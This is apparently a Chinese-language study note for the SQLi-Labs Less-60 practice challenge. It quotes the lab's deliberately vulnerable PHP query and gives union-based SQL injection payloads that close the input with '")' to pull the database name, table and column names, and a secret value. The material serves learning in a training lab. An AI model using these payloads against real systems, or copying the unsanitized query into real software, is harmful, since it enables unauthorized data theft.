# SQLi-Labs Less-60 Challenge-7 通关笔记

> Challenge-7 = **双引号 + 括号**。
>
> 而且源码写得绕：`$id = '("'.$id.'")'`。

---

## 一、基本信息

| 项目 | 内容 |
| --- | --- |
| 关卡 | Less-60 (Challenge-7) |
| 地址 | `http://localhost/sqli-labs/Less-60/` |
| 闭合 | **`")`** |
| 限制 | 10 次 |

---

## 二、后台代码

```php
$id=$_GET['id'];
$id = '("'.$id.'")';          // ★ 双引号 + 两层括号
$sql="SELECT * FROM security.users WHERE id=$id LIMIT 0,1";
```

**等价于 `id=("$id")` → 闭合 `")`**

---

## 三、payload

```
# 确认
?id=-1") union select 0,2,3 -- 
# → Login name : Dumb

# 库名
?id=-1") union select 0,database(),3 -- 

# 表名
?id=-1") union select 0,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 

# 列名
?id=-1") union select 0,group_concat(column_name),3
from information_schema.columns where table_name='<表名>' and table_schema=database() -- 

# secret
?id=-1") union select 0,<secret_XXXX>,3 from <表名> -- 
```

---

## 四、踩坑

- 我先试了 `)` 和 `"`，都不行——**必须 `")` 两个字符一起**
- 第一列给 0

---

## 五、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `")` |
| 技巧 | `union select 0,...` |
